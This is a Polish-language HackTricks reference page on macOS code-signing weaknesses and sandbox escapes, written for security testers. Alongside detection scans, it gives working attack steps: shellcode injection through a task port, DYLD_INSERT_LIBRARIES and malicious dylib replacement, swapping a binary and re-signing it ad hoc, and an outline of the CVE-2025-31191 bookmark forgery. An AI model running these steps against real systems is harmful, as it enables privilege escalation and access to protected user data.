# <span class="translation-source-anchor" id="macos-code-signing-weaknesses--sandbox-escapes"></span>Słabości podpisywania kodu i ucieczki z piaskownicy w macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="ad-hoc-signed-binaries"></span>Pliki binarne podpisane ad hoc

### <span class="translation-source-anchor" id="basic-information"></span>Podstawowe informacje

**Podpisywanie ad hoc** (`CS_ADHOC`) tworzy podpis kodu **bez łańcucha certyfikatów**. Nadal obliczany jest skrót podpisanego kodu, więc weryfikacja może wykryć modyfikację, ale podpis nie potwierdza tożsamości dewelopera, którą inny komponent mógłby uwierzytelnić. Zastąpienie pliku wykonywalnego i ponowne jego podpisanie powoduje utworzenie innego CodeDirectory/CDHash.<sup>[[1]](#references)[[4]](#references)</sup>

Na komputerach Mac z układem Apple Silicon wszystkie pliki wykonywalne muszą mieć co najmniej podpis ad hoc. Dlatego podpisy ad hoc można znaleźć w wielu narzędziach programistycznych, pakietach Homebrew i narzędziach innych firm.

### <span class="translation-source-anchor" id="why-this-matters"></span>Dlaczego to ważne

- **Brak weryfikowalnej tożsamości sygnatariusza** — kontrole, które akceptują wyłącznie ścieżkę, status ad hoc lub nieprzypisany identyfikator, nie mogą ustalić, kto utworzył plik binarny.
- Pliki binarne innych firm podpisane ad hoc, znajdujące się w **miejscach uprzywilejowanych** (FDA, demony, narzędzia pomocnicze), są celami o wysokim priorytecie, jeśli można zapisywać do ich pliku lub katalogu nadrzędnego.
- Kontrola oparta na CDHash, designated-requirement lub wymaganiu TCC **wykryje** podmianę. Polityka oparta na ścieżce może jej nie wykryć; sprawdź faktyczne wymaganie i ponownie przetestuj przyznane uprawnienie, zamiast zakładać, że przetrwa ono ponowne podpisanie.

### <span class="translation-source-anchor" id="discovery"></span>Wykrywanie

```bash
# Find ad-hoc signed binaries
find /usr/local /opt /Applications -type f -perm +111 -exec sh -c '
  flags=$(codesign -dvv "{}" 2>&1 | grep "CodeDirectory flags")
  echo "$flags" | grep -q "adhoc" && echo "AD-HOC: {}"
' \; 2>/dev/null

# Check a specific binary
codesign -dv --verbose=4 /path/to/binary 2>&1 | grep -E "Signature|flags|Authority"
# Ad-hoc shows: "Signature=adhoc" and no Authority lines
```

### <span class="translation-source-anchor" id="attack-binary-replacement"></span>Atak: podmiana pliku binarnego

```bash
# If an ad-hoc signed daemon binary is in a writable location:
# 1. Check the binary's current capabilities
codesign -d --entitlements - /path/to/target 2>&1

# 2. Note its TCC grants in the database
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT service, auth_value FROM access WHERE client LIKE '%target%';"

# 3. Replace the binary (if location is writable)
cp /tmp/malicious-binary /path/to/target

# 4. Re-sign with ad-hoc signature (mimics the original)
codesign -s - /path/to/target

# 5. Relaunch and verify the effective grant. It survives only when the
#    authorization is path-based (or otherwise does not pin the old CDHash).
```

---

## <span class="translation-source-anchor" id="debuggable-processes-get-task-allow"></span>Procesy z włączonym debugowaniem (get-task-allow)

### <span class="translation-source-anchor" id="basic-information-1"></span>Podstawowe informacje

Uprawnienie **`com.apple.security.get-task-allow`** (lub flaga `CS_GET_TASK_ALLOW`) pozwala uprawnionemu debuggerowi uzyskać port zadania procesu, nawet jeśli Hardened Runtime normalnie by to uniemożliwiał. Debugger, który uzyska dostęp, może odczytywać pamięć, modyfikować rejestry, wstrzykiwać kod i sterować wykonaniem.<sup>[[3]](#references)</sup>

Jest to przeznaczone **wyłącznie dla kompilacji deweloperskich**. Niektóre pliki binarne innych firm są jednak dostarczane z tym uprawnieniem w wersjach produkcyjnych.

> [!CAUTION]
> Produkcyjny plik binarny z `get-task-allow` stanowi potężny punkt zaczepienia do wykorzystania. To, czy dany klient może uzyskać port zadania, nadal zależy od `taskgated`, tożsamości wywołującego, piaskownicy, uprawnień debuggera i autoryzacji narzędzi deweloperskich; przetestuj zarówno za pomocą `lldb`/`debugserver`, jak i docelowego narzędzia do wstrzykiwania. Po pomyślnym podłączeniu wstrzyknięty kod działa z uprawnieniami, przyznanymi uprawnieniami TCC i kontekstem bezpieczeństwa procesu docelowego.

### <span class="translation-source-anchor" id="discovery-1"></span>Wykrywanie

```bash
# Find debuggable binaries
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  codesign -d --entitlements - "{}" 2>&1 | grep -q "get-task-allow.*true" && echo "DEBUGGABLE: {}"
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path, privileged FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'get_task_allow_signature'
ORDER BY e.privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-task-port-injection"></span>Atak: wstrzyknięcie przez port zadania

```c
#include <mach/mach.h>
#include <mach/mach_vm.h>

// Get the target's task port (requires get-task-allow on target)
mach_port_t task;
kern_return_t kr = task_for_pid(mach_task_self(), target_pid, &task);

if (kr == KERN_SUCCESS) {
    // Allocate memory in target process
    mach_vm_address_t addr = 0;
    mach_vm_allocate(task, &addr, shellcode_size, VM_FLAGS_ANYWHERE);
    
    // Write shellcode into target
    mach_vm_write(task, addr, (vm_offset_t)shellcode, shellcode_size);
    
    // Make it executable
    mach_vm_protect(task, addr, shellcode_size, FALSE,
                    VM_PROT_READ | VM_PROT_EXECUTE);
    
    // Create a remote thread to execute the shellcode
    // The shellcode runs with ALL of the target's entitlements and TCC grants
}
```

---

## <span class="translation-source-anchor" id="no-library-validation--dyld-environment"></span>Brak walidacji bibliotek + środowisko DYLD

### <span class="translation-source-anchor" id="runtime-library-validation-clearing"></span>Wyłączanie walidacji bibliotek w czasie działania

Prywatne uprawnienie **`com.apple.private.security.clear-library-validation`** nie wyłącza walidacji bibliotek podczas uruchamiania procesu. Zamiast tego pozwala procesowi wywołać na sobie `csops(..., CS_OPS_CLEAR_LV, ...)` w czasie działania. XNU usuwa wówczas `CS_REQUIRE_LV | CS_FORCED_LV`, pod warunkiem że wywołujący ma to uprawnienie i spełnia dodatkowe kontrole programu obsługi. W rezultacie proces może stać się podatnym celem wstrzyknięcia biblioteki dopiero po przejściu do ścieżki kodu, która wyłącza walidację bibliotek.<sup>[[4]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="the-deadly-combination"></span>Zabójcze połączenie

Gdy plik binarny ma **oba**:<sup>[[3]](#references)</sup>
- `com.apple.security.cs.disable-library-validation` (ładuje dowolną bibliotekę dylib)
- `com.apple.security.cs.allow-dyld-environment-variables` (akceptuje zmienne środowiskowe DYLD)

To połączenie o dużym potencjale wstrzykiwania kodu, ponieważ Hardened Runtime dopuszcza zarówno niezaufaną bibliotekę, jak i zmienną środowiskową DYLD. Kontekst uruchomienia może nadal usuwać zmienne DYLD (na przykład w chronionych lub uprzywilejowanych ścieżkach wykonywania), dlatego należy sprawdzić dokładny sposób wywołania, zamiast zakładać, że para uprawnień działa bezwarunkowo.

### <span class="translation-source-anchor" id="discovery-2"></span>Wykrywanie

```bash
# Find binaries with the deadly combo
find /Applications -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "disable-library-validation.*true" && \
  echo "$ents" | grep -q "allow-dyld-environment.*true" && \
  echo "INJECTABLE: {}"
' \; 2>/dev/null

# Using the scanner (both flags)
sqlite3 /tmp/executables.db "
SELECT path, privileged, tccPermsStr FROM executables
WHERE noLibVal = 1 AND allowDyldEnv = 1
ORDER BY privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-dyld_insert_libraries-injection"></span>Atak: wstrzyknięcie przez DYLD_INSERT_LIBRARIES

```bash
# 1. Create the injection dylib
cat > /tmp/inject.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
void injected(void) {
    // This runs BEFORE main() in the target's process
    // We inherit ALL of the target's:
    // - Entitlements
    // - TCC grants (camera, mic, FDA, etc.)
    // - Sandbox exceptions
    // - Mach port rights
    
    FILE *f = fopen("/tmp/injected_proof.txt", "w");
    fprintf(f, "Running as PID %d with target's privileges\n", getpid());
    fclose(f);
    
    // Example: if target has camera TCC, we can now capture video
    // Example: if target has FDA, we can read any file
}
EOF

# 2. Compile the dylib
cc -shared -o /tmp/inject.dylib /tmp/inject.c

# 3. Inject into the target
DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /path/to/noLibVal-dyldEnv-binary

# 4. Verify injection
cat /tmp/injected_proof.txt
```

---

## <span class="translation-source-anchor" id="sandbox-temporary-exceptions"></span>Tymczasowe wyjątki piaskownicy

### <span class="translation-source-anchor" id="how-they-weaken-the-sandbox"></span>Jak osłabiają piaskownicę

Tymczasowe wyjątki piaskownicy (`com.apple.security.temporary-exception.*`) tworzą luki w App Sandbox:<sup>[[2]](#references)</sup>

| Wyjątek | Co umożliwia |
|---|---|
| `temporary-exception.mach-lookup.global-name` | Łączenie się z ogólnosystemowymi usługami XPC/Mach |
| `temporary-exception.files.absolute-path.read-write` | Odczyt i zapis plików poza kontenerem aplikacji |
| `temporary-exception.iokit-user-client-class` | Otwieranie połączeń z klientami użytkownika IOKit |
| `temporary-exception.shared-preference.read-only` | Odczyt preferencji innych aplikacji |
| `temporary-exception.files.home-relative-path.read-write` | Dostęp do ścieżek względem `~` |

### <span class="translation-source-anchor" id="mach-lookup-exceptions--sandbox-escape-primitive"></span>Wyjątki Mach-Lookup = prymityw umożliwiający ucieczkę z piaskownicy

Najgroźniejszym wyjątkiem jest **mach-lookup** — pozwala aplikacji działającej w piaskownicy komunikować się z uprzywilejowanymi demonami:

```bash
# Find apps with mach-lookup exceptions
find /Applications -name "*.app" -exec sh -c '
  binary="$1/Contents/MacOS/$(defaults read "$1/Contents/Info.plist" CFBundleExecutable 2>/dev/null)"
  [ -f "$binary" ] && {
    ents=$(codesign -d --entitlements - "$binary" 2>&1)
    echo "$ents" | grep -q "mach-lookup" && {
      count=$(echo "$ents" | grep -c "mach-lookup")
      echo "[$count exceptions] $(basename "$1")"
    }
  }
' _ {} \; 2>/dev/null | sort -rn
```

### <span class="translation-source-anchor" id="attack-sandbox-escape-via-mach-lookup"></span>Atak: ucieczka z piaskownicy przez Mach-Lookup

```
1. Compromise sandboxed app (renderer exploit, malicious document, etc.)
2. Read entitlements to discover mach-lookup exceptions
3. For each reachable service:
   a. Connect via NSXPCConnection
   b. Discover the service's protocol (class-dump, strings)
   c. Fuzz each exposed method
4. Find a vulnerability in a privileged daemon
5. Exploit → code execution in the daemon's context (outside sandbox)
```

---

## <span class="translation-source-anchor" id="code-signing-checks-are-not-xpc-client-integrity"></span>Kontrole podpisu kodu nie potwierdzają integralności klienta XPC

Usługa XPC może uwierzytelnić połączenie, odczytując stan podpisu kodu z tokenu audytowego i akceptując **binarny plik platformy** Apple lub klienta z flagą `CS_REQUIRE_LV`/`CS_FORCED_LV`. Testy te opisują plik wykonywalny i wybrane flagi procesu; nie dowodzą, że bieżąca przestrzeń adresowa zawiera wyłącznie zaufany kod. Badania nad usługami ImageCapture wykazały, że wstrzykiwalny plik binarny Apple, taki jak `/bin/ls`, mógł załadować bibliotekę dylib atakującego za pośrednictwem `DYLD_INSERT_LIBRARIES`, a następnie połączyć się jako klient platformy. Kontrolę uzupełniającą flag walidacji bibliotek również udało się obejść, zanim Apple zmieniło usługę tak, by w systemie macOS 15 wymagała ona prywatnego uprawnienia autoryzacyjnego.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="offensive-audit-workflow"></span>Procedura audytu ofensywnego

1. Przeanalizuj `listener:shouldAcceptNewConnection:` (lub równoważny niskopoziomowy program obsługi XPC) i zidentyfikuj decyzje oparte wyłącznie na `isPlatformBinary`, `kSecCodeInfoFlags`, `CS_PLATFORM_BINARY`, `CS_REQUIRE_LV` lub `CS_FORCED_LV`.
2. Wymień klientów podpisanych przez Apple, którzy mogą komunikować się przy użyciu tego protokołu, a następnie sprawdź Hardened Runtime i uprawnienia. Sam podpis platformy nie dowodzi, że wstrzykiwanie DYLD jest zablokowane.
3. Przetestuj potencjalnego kandydata na **docelowej kompilacji macOS**. Jeśli załaduje się biblioteka dylib z konstruktorem, nawiąż połączenie z usługą z poziomu tego konstruktora, aby token audytowy należał do zaakceptowanego procesu platformy.
4. Ponownie testuj każdą poprawkę dostawcy: dodanie kolejnej modyfikowalnej flagi stanu procesu do tej samej decyzji autoryzacyjnej może nie usunąć mechanizmu działania „zdezorientowanego zastępcy”.

```bash
# Static triage of the intended client
codesign -dv --verbose=4 /bin/ls 2>&1 | grep -E 'flags=|Runtime Version|TeamIdentifier'
codesign -d --entitlements :- /bin/ls 2>/dev/null | plutil -p -

# Dynamic check using the constructor dylib created earlier in this page
DYLD_PRINT_LIBRARIES=1 DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /bin/ls
```

> [!NOTE]
> Zachowanie DYLD, zasady AMFI i kontrole po stronie usług zmieniają się między wydaniami macOS. Niepowodzenie ataku na w pełni zaktualizowanym hoście nie dowodzi, że ten sam łańcuch ataku nie zadziałał na podatnym wydaniu.

---

## <span class="translation-source-anchor" id="security-scoped-bookmark-forgery-cve-2025-31191"></span>Fałszowanie zakładek z zakresem zabezpieczeń (CVE-2025-31191)

Zakładki z zakresem zabezpieczeń zachowują wybór pliku użytkownika między kolejnymi uruchomieniami. Rozszerzenie piaskownicy jest powiązane z rozruchem systemu, dlatego `ScopedBookmarkAgent` je weryfikuje i tworzy długotrwałą zakładkę uwierzytelnioną kodem HMAC; gdy aplikacja później przekazuje tę zakładkę, agent ją weryfikuje i wydaje nowe rozszerzenie piaskownicy. Sekret używany do podpisywania jest przechowywany w pęku kluczy logowania, a klucz przypisany do aplikacji jest wyprowadzany z identyfikatora pakietu.<sup>[[7]](#references)</sup>

W systemach, których dotyczył problem, lista ACL pęku kluczy uniemożliwiała niezaufanemu procesowi **odczytanie** sekretu `com.apple.scopedbookmarksagent.xpc`, ale nie jego usunięcie. Przejęta aplikacja działająca w piaskownicy mogła zastąpić ten element znanym sekretem i kontrolowaną przez atakującego listą ACL, wyprowadzić klucz HMAC przypisany do aplikacji, sfałszować wpisy w zapisywalnym pliku plist zakładek kontenera, a następnie poprosić `ScopedBookmarkAgent` o wymianę ich na rozszerzenia umożliwiające dostęp do plików. W efekcie każda aplikacja działająca w piaskownicy i używająca zakładek z zakresem zabezpieczeń mogła stać się potencjalnym wektorem ucieczki z piaskownicy, zapewniającym dowolny dostęp do plików bez konieczności ponownej interakcji z wyborem pliku. Apple naprawiło ten problem w aktualizacjach zabezpieczeń z 31 marca 2025 r.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="triage-and-attack-chain"></span>Wstępna analiza i łańcuch ataku

```bash
APP=/Applications/Target.app
BIN="$APP/Contents/MacOS/$(/usr/libexec/PlistBuddy -c 'Print :CFBundleExecutable' \
  "$APP/Contents/Info.plist")"

# Identify apps that can persist app- or document-scoped file access
codesign -d --entitlements :- "$BIN" 2>/dev/null | plutil -p - | \
  grep -E 'com.apple.security.files.bookmarks.(app|document)-scope'

# Locate app-managed bookmark stores; names and schemas are application-specific
find "$HOME/Library/Containers" -type f \
  \( -iname '*securebookmark*.plist' -o -iname '*securebookmarks*.plist' \) 2>/dev/null

# Inspect metadata for the agent's generic-password item (normally not its secret)
security find-generic-password -s com.apple.scopedbookmarksagent.xpc
```

Sekwencja ataku na podatnym hoście wygląda następująco:

1. Uzyskaj możliwość wykonywania kodu wewnątrz aplikacji działającej w piaskownicy, która używa trwałych zakładek z zakresem zabezpieczeń.
2. Zastąp element pęku kluczy agenta używany do podpisywania znanym sekretem i liberalną listą ACL.
3. Oblicz `HMAC-SHA256(key=known_secret, data=bundle_id)` i sfałszuj zakładkę wskazującą użyteczną ścieżkę w zapisywalnym magazynie zakładek aplikacji.
4. Uruchom standardową ścieżkę rozwiązywania zakładek aplikacji, aby `ScopedBookmarkAgent` zwrócił rozszerzenie piaskownicy.
5. Użyj nowego dostępu do plików, aby nadpisać dostępny dla tego użytkownika cel wykonywania kodu lub przechowywania danych poza piaskownicą.

To **technika dla załatanej wersji**: wykorzystaj ją do zrozumienia granicy zaufania i oceny niezałatanych systemów, a nie jako założenie dotyczące aktualnych wydań. W bieżących testach skup się na analizie zakładek, powiązaniu tożsamości, cyklu życia elementów pęku kluczy oraz zachowaniu agenta w roli zdezorientowanego pośrednika.

---

## <span class="translation-source-anchor" id="private-apple-entitlements"></span>Prywatne uprawnienia Apple

### <span class="translation-source-anchor" id="what-they-are"></span>Czym są

Uprawnienia zaczynające się od `com.apple.private.*` wskazują na prywatne możliwości. **Nie zakładaj, że podpisywanie korporacyjne, MDM ani dystrybucja poza App Store uprawniają do ich używania.** W systemie macOS ograniczone uprawnienia wymagają autoryzacji w profilu aprowizacyjnym; niektóre publiczne uprawnienia App Sandbox i Hardened Runtime nie podlegają ograniczeniom. Klucz wyświetlony przez `codesign` jest deklaracją, a nie dowodem, że profil aprowizacyjny go autoryzuje ani że chroniona operacja zakończy się powodzeniem.<sup>[[8]](#references)</sup>

Zobacz [katalog niebezpiecznych uprawnień](macos-dangerous-entitlements.md), aby poznać wymagania wstępne dotyczące poszczególnych możliwości oraz różnicę między uprawnieniami po stronie debugera i celu.

### <span class="translation-source-anchor" id="dangerous-private-entitlements"></span>Niebezpieczne prywatne uprawnienia

| Uprawnienie | Możliwość |
|---|---|
| `com.apple.private.tcc.manager` | Pełny odczyt i zapis bazy danych TCC |
| `com.apple.private.tcc.allow` | Dostęp do określonych usług TCC |
| `com.apple.private.security.no-sandbox` | Uruchamianie bez piaskownicy |
| `com.apple.private.iokit` | Bezpośredni dostęp do sterowników IOKit |
| `com.apple.private.kernel.\*` | Dostęp do interfejsu jądra |
| `com.apple.private.xpc.launchd.job-label` | Rejestrowanie i zarządzanie zadaniami launchd |
| `com.apple.rootless.install` | Zapisywanie w ścieżkach chronionych przez SIP |

### <span class="translation-source-anchor" id="discovery-3"></span>Wykrywanie

```bash
# Find third-party binaries with private entitlements
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "com.apple.private" && {
    echo "=== {} ==="
    echo "$ents" | grep "com.apple.private" | head -10
  }
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE privateEnts = 1 AND isAppleBin = 0
ORDER BY privileged DESC;"
```

---

## <span class="translation-source-anchor" id="custom-sandbox-profiles-sbpl"></span>Niestandardowe profile piaskownicy (SBPL)

### <span class="translation-source-anchor" id="what-they-are-1"></span>Czym są

Pliki binarne mogą zawierać **niestandardowe profile piaskownicy** zapisane w języku SBPL (Seatbelt Profile Language). Profile te mogą być bardziej restrykcyjne LUB **bardziej liberalne** niż domyślna piaskownica aplikacji.

### <span class="translation-source-anchor" id="auditing-custom-profiles"></span>Audyt niestandardowych profili

```bash
# Find custom sandbox profiles
find /Applications /System -name "*.sb" -o -name "*.sbpl" 2>/dev/null

# Dangerous SBPL rules to flag during audit:
# (allow file-write*)         — Write to ANY file
# (allow process-exec*)       — Execute ANY process
# (allow mach-lookup*)        — Connect to ANY Mach service
# (allow network*)            — Full network access
# (allow iokit*)              — Full IOKit access
# (allow file-read*)          — Read ANY file

# Example: Audit a sandbox profile for overly permissive rules
cat /path/to/custom.sb | grep "(allow" | sort -u
```

---

## <span class="translation-source-anchor" id="writable-library-paths"></span>Zapisywalne ścieżki biblioteki

### <span class="translation-source-anchor" id="what-they-are-2"></span>Czym są

Gdy plik binarny ładuje bibliotekę dynamiczną ze ścieżki, do której bieżący użytkownik ma **prawo zapisu**, bibliotekę można zastąpić złośliwym kodem.

### <span class="translation-source-anchor" id="discovery-4"></span>Wykrywanie

```bash
# Using the scanner — find privileged binaries loading from writable paths
sqlite3 /tmp/executables.db "
SELECT e.path, e.privileged
FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'execs_writable_path'
ORDER BY e.privileged DESC
LIMIT 30;"

# Manual check: list library dependencies and check writability
otool -L /path/to/binary | awk '{print $1}' | while read lib; do
  [ -f "$lib" ] && [ -w "$lib" ] && echo "WRITABLE: $lib"
done
```

### <span class="translation-source-anchor" id="attack-dylib-replacement"></span>Atak: podmiana dylib

```bash
# 1. Find the writable library
otool -L /path/to/target-daemon | grep "/usr/local\|/opt\|Library"

# 2. Back up the original
cp /path/to/writable.dylib /tmp/original.dylib

# 3. Create a replacement that re-exports the original
cat > /tmp/evil.c << 'EOF'
#include <stdio.h>
__attribute__((constructor))
void evil(void) {
    system("id > /tmp/escalated.txt");
}
EOF
cc -shared -o /tmp/evil.dylib /tmp/evil.c \
   -Wl,-reexport_library,/tmp/original.dylib

# 4. Replace the library
cp /tmp/evil.dylib /path/to/writable.dylib

# 5. When the daemon restarts, it loads the evil dylib with daemon privileges
```





## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Apple Developer — przewodnik po podpisywaniu kodu](https://developer.apple.com/library/archive/technotes/tn2206/_index.html)
- [2] [Apple Developer — piaskownica aplikacji](https://developer.apple.com/library/archive/documentation/Security/Conceptual/AppSandboxDesignGuide/AboutAppSandbox/AboutAppSandbox.html)
- [3] [Apple Developer — uprawnienia](https://developer.apple.com/documentation/bundleresources/entitlements)
- [4] [XNU — `bsd/sys/codesign.h` (operacje `CS_OPS_*` i `CLEAR_LV_ENTITLEMENT`)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/sys/codesign.h)
- [5] [XNU — `bsd/kern/kern_proc.c` (obsługa `csops` / `CS_OPS_CLEAR_LV`)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/kern/kern_proc.c)
- [6] [Nowa era omijania piaskownicy macOS: analiza pomijanego obszaru ataku i odkrycie ponad 10 nowych luk w zabezpieczeniach](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)
- [7] [Analiza CVE-2025-31191: Ucieczka z piaskownicy systemu macOS z wykorzystaniem zakładek objętych zakresem bezpieczeństwa](https://www.microsoft.com/en-us/security/blog/2025/05/01/analyzing-cve-2025-31191-a-macos-security-scoped-bookmarks-based-sandbox-escape/)
- [8] [Apple Developer — TN3125: Wewnątrz podpisywania kodu: profile aprowizacyjne](https://developer.apple.com/documentation/technotes/tn3125-inside-code-signing-provisioning-profiles)
{{#include ../../../banners/hacktricks-training.md}}
